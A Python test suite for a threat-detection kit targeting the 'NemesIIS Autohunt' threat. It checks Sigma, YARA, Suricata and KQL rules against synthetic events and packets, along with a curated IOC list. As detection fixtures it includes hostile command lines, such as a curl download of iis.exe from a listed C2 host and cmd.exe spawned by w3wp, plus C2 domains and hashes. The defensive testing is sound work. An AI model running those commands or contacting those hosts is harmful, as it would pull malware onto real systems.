#!/usr/bin/env python3
"""Tests for the NemesIIS Autohunt kit update, using synthetic, benign fixtures only.
No malware, no exploit payload, no network traffic to any real host."""
import csv, glob, os, sys, subprocess, json
HERE = os.path.dirname(os.path.abspath(__file__))
# Kit root: KIT env var if set, otherwise the repo root two levels above this script (tests/autohunt/).
KIT = os.environ.get('KIT') or os.path.abspath(os.path.join(HERE, '..', '..'))
PROP = KIT  # the Autohunt files live side by side with the kit's own files
# Test output goes to a temp folder, never into the repo.
import tempfile
sys.path.insert(0, HERE)
from sigma_eval import load, fires
results = []; fails = 0
def rec(name, ok, detail=''):
    global fails
    fails += (not ok); results.append((ok, name)); print(('PASS' if ok else 'FAIL'), name, ('-> ' + detail) if detail else '')

# T1 pySigma load/validate Autohunt rules, plus kit rules
from sigma.collection import SigmaCollection
from sigma.validators.core import validators as cv
from sigma.validation import SigmaValidator
prop = sorted(glob.glob(os.path.join(PROP, 'detections/sigma/autohunt_*.yml')))
kit = sorted(glob.glob(os.path.join(KIT, 'detections/sigma/*.yml')))
for label, files in [('autohunt', prop), ('kit (existing)', kit)]:
    coll = SigmaCollection.load_ruleset(files, collect_errors=True)
    errs = [e for r in coll.rules for e in r.errors]
    issues = SigmaValidator(cv.values()).validate_rules(coll.rules)
    rec(f'T1 pySigma load {label}: {len(coll.rules)} rules / {len(files)} files', not errs, f'parse errors {len(errs)}, validator issues {len(issues)}' + ''.join(f' [{type(i).__name__}: {getattr(i, "severity", "")}]' for i in issues))
try:
    from sigma.backends.kusto import KustoBackend
    from sigma.pipelines.microsoftxdr import microsoft_xdr_pipeline
    be = KustoBackend(processing_pipeline=microsoft_xdr_pipeline())
    conv = {}
    for f in prop:
        r = SigmaCollection.load_ruleset([f]).rules[0]
        try: conv[os.path.basename(f)] = be.convert_rule(r)[0]
        except Exception as ex: conv[os.path.basename(f)] = 'NOT CONVERTIBLE: ' + type(ex).__name__
    n_ok = sum(not v.startswith('NOT') for v in conv.values())
    notconv = sorted(k for k, v in conv.items() if v.startswith('NOT'))
    rec('T1b KQL conversion of Autohunt rules (Microsoft XDR pipeline)', n_ok == 5 and notconv == ['autohunt_dns_c2.yml'], f'{n_ok}/{len(conv)} converted; not convertible: {notconv} (dns_query logsource has no XDR table mapping; use hand-written KQL AH04 or DNS logs)')
    for k, v in conv.items(): print('    ', k, '::', v[:500])
except Exception as ex:
    rec('T1b KQL conversion', False, str(ex))

kit_w3 = load(os.path.join(KIT, 'detections/sigma/nemesiis_w3wp_suspicious_child.yml'))[0]
rec('T2 evaluator sanity: kit w3wp rule fires on w3wp->cmd', fires(kit_w3, {'ParentImage': r'C:\Windows\System32\inetsrv\w3wp.exe', 'Image': r'C:\Windows\System32\cmd.exe', 'CommandLine': 'cmd.exe /c whoami'}))
rec('T2 evaluator sanity: kit w3wp rule quiet on explorer->cmd', not fires(kit_w3, {'ParentImage': r'C:\Windows\explorer.exe', 'Image': r'C:\Windows\System32\cmd.exe', 'CommandLine': 'cmd.exe'}))

rules = {os.path.basename(f): load(f)[0] for f in prop}
short = lambda n: n.replace('.yml', '')

for row in csv.DictReader(open(os.path.join(HERE, 'fixtures/process_events.csv'))):
    ev = {k: row[k] for k in ('ParentImage', 'Image', 'CommandLine', 'Hashes')}
    hit = [short(n) for n, r in rules.items() if r['logsource'].get('category') == 'process_creation' and fires(r, ev)]
    kit_hit = fires(kit_w3, ev)
    exp = row['expect']
    if exp == 'none': ok = not hit
    elif exp == 'kit_w3wp_suspicious_child': ok = kit_hit and not hit
    else: ok = exp in hit
    rec(f"T3 process {row['case']} (expect {exp})", ok, f"autohunt hits {hit}; kit w3wp-child rule {'hit' if kit_hit else 'quiet'}")

fr = rules['autohunt_payload_file_create.yml']
for path, exp in [(r'C:\Windows\Temp\sihosts.exe', True), (r'C:\ProgramData\iis.exe', True), (r'C:\inetpub\wwwroot\iis.exe', True),
                  (r'C:\Windows\System32\sihost.exe', False), (r'C:\Windows\System32\inetsrv\iisrstas.exe', False), (r'C:\tools\myiis.exe.bak', False)]:
    got = fires(fr, {'TargetFilename': path})
    rec(f'T4 file_event {path} (expect {"hit" if exp else "quiet"})', got == exp)

for row in csv.DictReader(open(os.path.join(HERE, 'fixtures/network_events.csv'))):
    host = row['DestinationHostname']
    net = fires(rules['autohunt_network_c2.yml'], {'DestinationHostname': host, 'RemoteUrl': row['DestinationUrl']})
    dns = fires(rules['autohunt_dns_c2.yml'], {'QueryName': host})
    ipd = fires(rules['autohunt_compromised_server_zone_fetch.yml'], {'DestinationHostname': host})
    exp = row['expect']
    ok = {'none': not (net or dns or ipd), 'autohunt_c2': net and dns and not ipd, 'autohunt_ipdeny': ipd and not (net or dns)}[exp]
    rec(f"T5 network {row['case']} {host} (expect {exp})", ok, f'network_c2={net} dns_c2={dns} ipdeny_hunt={ipd}')

shape = load(os.path.join(KIT, 'detections/sigma/nemesiis_iis_request_shape.yml'))[0]
fields = None; benign_hits = []; mal_hits = []; n_b = n_m = 0
for line in open(os.path.join(HERE, 'fixtures/iis_benign_and_synthetic.log')):
    line = line.rstrip('\n')
    if line.startswith('#Fields:'): fields = line.split(': ', 1)[1].split(); continue
    if line.startswith('#'): continue
    p = line.split(' '); ev = dict(zip(fields, p))
    h = fires(shape, ev)
    if p[8] in ('203.0.113.50', '203.0.113.51'): n_m += 1; mal_hits.append(h)
    else: n_b += 1; benign_hits.append(h)
rec(f'T6 IIS log: kit request-shape rule on {n_m} synthetic NemesIIS-shape lines', n_m > 0 and all(mal_hits))
rec(f'T6 IIS log: kit request-shape rule quiet on {n_b} benign lines (incl. query containing "iis.exe")', n_b > 0 and not any(benign_hits))

import yara
yr = yara.compile(filepath=os.path.join(PROP, 'detections/yara/autohunt.yar'))
pos = {
 'NemesIIS_Autohunt_Strings': b'INERT\x00NemesIIS Autohunt\x00txt.pi\x00[mode] random country loop\x00',
 'NemesIIS_Autohunt_C2_Strings': b'INERT i.jiancai008.com/sys/iis.exe x.trustx.cc/iispost.php',
}
for want, data in pos.items():
    hits = {m.rule for m in yr.match(data=data)}; rec(f'T7 YARA positive {want}', want in hits, str(sorted(hits)))
for name, data in {'benign_text': b'NemesIIS is a vulnerability name in a blog post about IIS.', 'benign_pe_like': b'MZ' + b'\x00' * 200 + b'sihost.exe', 'benign_domain': b'visit example.com/sys/other.exe'}.items():
    hits = [m.rule for m in yr.match(data=data)]; rec(f'T7 YARA negative {name}', not hits, str(hits))

work = tempfile.mkdtemp(prefix='autohunt-suricata-')
rules_file = os.path.join(PROP, 'detections/suricata/autohunt.rules')
tt = subprocess.run(['suricata', '-T', '-S', rules_file, '-l', work, '-c', '/etc/suricata/suricata.yaml'], capture_output=True, text=True)
out = (tt.stderr or tt.stdout).strip().splitlines()
rec('T8 Suricata -T syntax check of Autohunt rules', tt.returncode == 0, out[-1] if out else '')
from scapy.all import IP, UDP, TCP, DNS, DNSQR, Raw, wrpcap
pkts = []; sport = [41000]
def dns(cli, qname):
    sport[0] += 1
    pkts.append(IP(src=cli, dst='10.0.0.53')/UDP(sport=sport[0], dport=53)/DNS(rd=1, qd=DNSQR(qname=qname)))
def flow(cli, srv, req):
    sport[0] += 1; sp = sport[0]; c, s = 1000, 5000
    resp = b'HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\n\r\n'
    pkts.extend([IP(src=cli, dst=srv)/TCP(sport=sp, dport=80, flags='S', seq=c),
      IP(src=srv, dst=cli)/TCP(sport=80, dport=sp, flags='SA', seq=s, ack=c+1),
      IP(src=cli, dst=srv)/TCP(sport=sp, dport=80, flags='A', seq=c+1, ack=s+1),
      IP(src=cli, dst=srv)/TCP(sport=sp, dport=80, flags='PA', seq=c+1, ack=s+1)/Raw(req),
      IP(src=srv, dst=cli)/TCP(sport=80, dport=sp, flags='PA', seq=s+1, ack=c+1+len(req))/Raw(resp),
      IP(src=cli, dst=srv)/TCP(sport=sp, dport=80, flags='FA', seq=c+1+len(req), ack=s+1+len(resp)),
      IP(src=srv, dst=cli)/TCP(sport=80, dport=sp, flags='FA', seq=s+1+len(resp), ack=c+2+len(req)),
      IP(src=cli, dst=srv)/TCP(sport=sp, dport=80, flags='A', seq=c+2+len(req), ack=c+2+len(resp))])
def req(host, path): return f'GET {path} HTTP/1.1\r\nHost: {host}\r\nUser-Agent: inert-test\r\nConnection: close\r\n\r\n'.encode()
H = '10.0.0.20'
for q in ['i.jiancai008.com', 'ftp.jiancai008.com', 'zhzy999.net', 'x.trustx.cc', 'www.ipdeny.com']: dns(H, q)
for q in ['www.example.com', 'jiancai008.com.example.net', 'notzhzy999.net', 'ipdeny.com.example.org']: dns(H, q)
flow(H, '203.0.113.80', req('i.jiancai008.com', '/sys/iis.exe'))
flow(H, '203.0.113.81', req('x.trustx.cc', '/iispost.php'))
flow(H, '203.0.113.82', req('cdn.example.com', '/sys/iis.exe'))
flow(H, '203.0.113.83', req('www.example.com', '/index.html'))
flow(H, '203.0.113.84', req('www.example.com', '/iispost.php.bak'))
pcap = os.path.join(work, 'synthetic_autohunt.pcap'); wrpcap(pcap, pkts)
ef = os.path.join(work, 'eve.json')
if os.path.exists(ef): os.remove(ef)
subprocess.run(['suricata', '-r', pcap, '-S', rules_file, '-l', work, '-c', '/etc/suricata/suricata.yaml', '-k', 'none'], capture_output=True, text=True)
from collections import Counter
c = Counter()
if os.path.exists(ef):
    for l in open(ef):
        j = json.loads(l)
        if j.get('event_type') == 'alert': c[j['alert']['signature_id']] += 1
print('    alert counts by SID:', dict(sorted(c.items())))
for sid, exp in [(1427511, 2), (1427512, 1), (1427513, 1), (1427517, 1), (1427514, 1), (1427515, 1), (1427516, 2)]:
    rec(f'T8 Suricata SID {sid} alert count', c.get(sid, 0) == exp, f'got {c.get(sid, 0)}, expected {exp}')


# ---- FP tightening checks
import re as _re
# FP-1 process rule: CommandLine no longer matches iis.exe.log / myiis.exe / iis.exe.bak (also covered by T3 fixture rows)
pr = rules['autohunt_payload_process_or_file.yml']
for cl in [r'cmd.exe /c dir C:\inetpub\logs\iis.exe.log', r'type C:\logs\sihosts.exe.old', r'C:\tools\myiis.exe']:
    rec(f'FP-1 process CommandLine quiet: {cl}', not fires(pr, {'Image': r'C:\Windows\System32\cmd.exe', 'CommandLine': cl}))
for cl in [r'cmd.exe /c C:\ProgramData\iis.exe', r'"C:\Windows\Temp\sihosts.exe" -scan', r'curl http://x.trustx.cc/sys/iis.exe -o a.exe', r'iis.exe']:
    rec(f'FP-1 process CommandLine still hits: {cl}', fires(pr, {'Image': r'C:\Windows\System32\cmd.exe', 'CommandLine': cl}))

# FP-2 Sigma network: paths only count on the published C2 hosts, and only at the end of the path
nr = rules['autohunt_network_c2.yml']
for host, url, exp in [('cdn.example.com', 'http://cdn.example.com/sys/iis.exe', False), ('intranet.example.com', 'http://intranet.example.com/iispost.php', False),
                       ('cdn.example.com', 'http://cdn.example.com/sys/iis.exe.bak', False), ('x.trustx.cc', 'http://x.trustx.cc/iispost.php', True),
                       ('i.jiancai008.com', 'http://i.jiancai008.com/sys/iis.exe?x=1', True), ('jiancai008.com.example.net', 'http://jiancai008.com.example.net/', False)]:
    got = fires(nr, {'DestinationHostname': host, 'RemoteUrl': url})
    rec(f'FP-2 Sigma network {url} (expect {"hit" if exp else "quiet"})', got == exp)

# FP-3 Suricata SID 1427514 / 1427515 scoped: unrelated hosts, .bak and look-alike hosts stay quiet; C2 hosts still alert
for hst, pth in [('cdn.example.com', '/sys/iis.exe.bak'), ('intranet.example.com', '/iispost.php'), ('jiancai008.com.example.net', '/sys/iis.exe'),
                 ('nottrustx.cc', '/iispost.php'), ('i.zhzy999.net', '/sys/iis.exe?id=7'), ('ftp.jiancai008.com', '/iispost.php?ok=1')]:
    flow(H, '203.0.113.90', req(hst, pth))
pcap2 = os.path.join(work, 'synthetic_autohunt_fp.pcap'); wrpcap(pcap2, pkts)
work2 = os.path.join(work, 'fp'); os.makedirs(work2, exist_ok=True)
subprocess.run(['suricata', '-r', pcap2, '-S', rules_file, '-l', work2, '-c', '/etc/suricata/suricata.yaml', '-k', 'none'], capture_output=True, text=True)
per_flow = {}
ef2 = os.path.join(work2, 'eve.json')
if os.path.exists(ef2):
    for l in open(ef2):
        j = json.loads(l)
        if j.get('event_type') == 'alert' and 'http' in j:
            key = (j['http'].get('hostname'), j['http'].get('url'))
            per_flow.setdefault(key, set()).add(j['alert']['signature_id'])
c2 = Counter(s for v in per_flow.values() for s in v)
print('    FP pcap alerts by (host, url):', {f'{k[0]}{k[1]}': sorted(v) for k, v in sorted(per_flow.items(), key=str)})
def sids(h_, u_): return per_flow.get((h_, u_), set())
rec('FP-3 Suricata SID 1427514 quiet on cdn.example.com/sys/iis.exe', 1427514 not in sids('cdn.example.com', '/sys/iis.exe'))
rec('FP-3 Suricata SID 1427514 quiet on cdn.example.com/sys/iis.exe.bak', 1427514 not in sids('cdn.example.com', '/sys/iis.exe.bak'))
rec('FP-3 Suricata SID 1427514 quiet on look-alike jiancai008.com.example.net/sys/iis.exe', 1427514 not in sids('jiancai008.com.example.net', '/sys/iis.exe'))
rec('FP-3 Suricata SID 1427515 quiet on intranet.example.com/iispost.php', 1427515 not in sids('intranet.example.com', '/iispost.php'))
rec('FP-3 Suricata SID 1427515 quiet on www.example.com/iispost.php.bak', 1427515 not in sids('www.example.com', '/iispost.php.bak'))
rec('FP-3 Suricata SID 1427515 quiet on look-alike nottrustx.cc/iispost.php', 1427515 not in sids('nottrustx.cc', '/iispost.php'))
rec('FP-3 Suricata SID 1427514 still alerts on i.jiancai008.com/sys/iis.exe', 1427514 in sids('i.jiancai008.com', '/sys/iis.exe'))
rec('FP-3 Suricata SID 1427514 still alerts on i.zhzy999.net/sys/iis.exe?id=7 (query string)', 1427514 in sids('i.zhzy999.net', '/sys/iis.exe?id=7'))
rec('FP-3 Suricata SID 1427515 still alerts on x.trustx.cc/iispost.php', 1427515 in sids('x.trustx.cc', '/iispost.php'))
rec('FP-3 Suricata SID 1427515 still alerts on ftp.jiancai008.com/iispost.php?ok=1 (query string)', 1427515 in sids('ftp.jiancai008.com', '/iispost.php?ok=1'))

# FP-4 KQL AH04 / AH01: evaluate the query's own predicates (host extraction + domain/path regex, command-line regex) in Python.
# KQL 'matches regex' uses .NET regex; these patterns use syntax shared with Python re.
kql = open(os.path.join(PROP, 'detections/kql/autohunt_hunting.kql')).read()
ah04 = kql.split('// ---- AH04')[1].split('// ---- AH05')[0]
ah01 = kql.split('// ---- AH01')[1].split('// ---- AH02')[0]
rec('FP-4 KQL AH04 no longer uses has_any', 'has_any' not in ah04)
rec('FP-4 KQL AH01 command line no longer uses has_any', 'has_any' not in ah01)
m_host = _re.search(r'extract\(@"(.*?)", 1, RemoteUrl\)', ah04)
m_path = _re.search(r'RemoteUrl matches regex @"(.*?)"\s*$', ah04, _re.M)
m_cmd = _re.search(r'ProcessCommandLine matches regex @"(.*?)"\s*$', ah01, _re.M)
doms = ['jiancai008.com', 'zhzy999.net', 'trustx.cc']
def ah04_hit(u):
    host = _re.search(m_host.group(1), u).group(1).lower()
    return host in doms or any(host.endswith('.' + d) for d in doms) or _re.search(m_path.group(1), u) is not None
for u, exp in [('i.jiancai008.com', True), ('http://x.trustx.cc/iispost.php', True), ('https://ftp.jiancai008.com:8080/a', True), ('zhzy999.net', True),
               ('jiancai008.com.example.net', False), ('http://jiancai008.com.example.net/iispost.php', False), ('nottrustx.cc', False),
               ('http://evil-zhzy999.net.example.org/', False), ('http://cdn.example.com/sys/iis.exe', False), ('http://intranet.example.com/iispost.php', False),
               ('http://www.example.com/?ref=x.trustx.cc', False)]:
    rec(f'FP-4 KQL AH04 {u} (expect {"hit" if exp else "quiet"})', ah04_hit(u) == exp)
def ah01_hit(fn, cl):
    return fn.lower() in ('sihosts.exe', 'iis.exe') or _re.search(m_cmd.group(1), cl) is not None
for fn, cl, exp in [('cmd.exe', r'cmd.exe /c dir C:\inetpub\logs\iis.exe.log', False), ('cmd.exe', r'C:\tools\myiis.exe', False),
                    ('sihost.exe', 'sihost.exe', False), ('cmd.exe', r'cmd.exe /c C:\ProgramData\iis.exe', True), ('iis.exe', 'iis.exe', True),
                    ('cmd.exe', r'curl http://x.trustx.cc/sys/iis.exe -o a', True)]:
    rec(f'FP-4 KQL AH01 {fn} | {cl} (expect {"hit" if exp else "quiet"})', ah01_hit(fn, cl) == exp)

# FP-5 YARA: the rule notes that write-ups quoting the strings match; confirm the documented behaviour
yar_text = open(os.path.join(PROP, 'detections/yara/autohunt.yar')).read()
rec('FP-5 YARA rule file carries the write-up / quotation note', 'quote the strings' in yar_text and 'write-ups' in yar_text)
writeup = b'ESET: the NemesIIS Autohunt binary shows "NemesIIS Autohunt", txt.pi and [mode] random country loop; C2 i.jiancai008.com/sys/iis.exe, x.trustx.cc/iispost.php'
wh = [m.rule for m in yr.match(data=writeup)]
rec('FP-5 YARA matches an inert write-up quoting the strings (documented, expected)', len(wh) > 0, str(sorted(wh)))

cur = list(csv.DictReader(open(os.path.join(KIT, 'detections/iocs/nemesiis_iocs_curated.csv'))))
ah = [r for r in cur if 'Autohunt' in r['context']]
want = {('sha1', 'dc7354f29d4c16dd1311f0fe6cca734d297c321b'), ('sha1', '9f958b7bc46e3f8cbf64a56523d261524f4f1d6e'),
        ('filename', 'sihosts.exe'), ('filename', 'iis.exe'), ('domain', 'jiancai008.com'), ('domain', 'zhzy999.net'),
        ('domain', 'trustx.cc'), ('domain', 'ftp.jiancai008.com'), ('url', 'i.jiancai008.com/sys/iis.exe'),
        ('url', 'i.zhzy999.net/sys/iis.exe'), ('url', 'x.trustx.cc/sys/iis.exe'), ('url', 'x.trustx.cc/iispost.php')}
got = {(r['type'], r['value']) for r in ah}
rec('T9 curated CSV holds the 12 ESET Autohunt rows (appended, merged)', got == want and len(ah) == 12, f'{len(ah)} rows; missing {sorted(want - got)}; extra {sorted(got - want)}')
rec('T9 curated CSV rows all cite an ESET Research source', all('x.com/ESETresearch' in r['source'] for r in ah))
g = subprocess.run(['git', '-C', KIT, 'status', '--porcelain'], capture_output=True, text=True).stdout.strip()
h = subprocess.run(['git', '-C', KIT, 'rev-parse', '--short', 'HEAD'], capture_output=True, text=True).stdout.strip()
rec('T10 kit repo HEAD is 1e618b6, the published Autohunt commit (nothing committed since)', h == '1e618b6', f'HEAD {h}; working tree: {g!r}')

print(f'\nTOTAL: {len(results)} checks, {len(results)-fails} passed, {fails} failed')
sys.exit(1 if fails else 0)
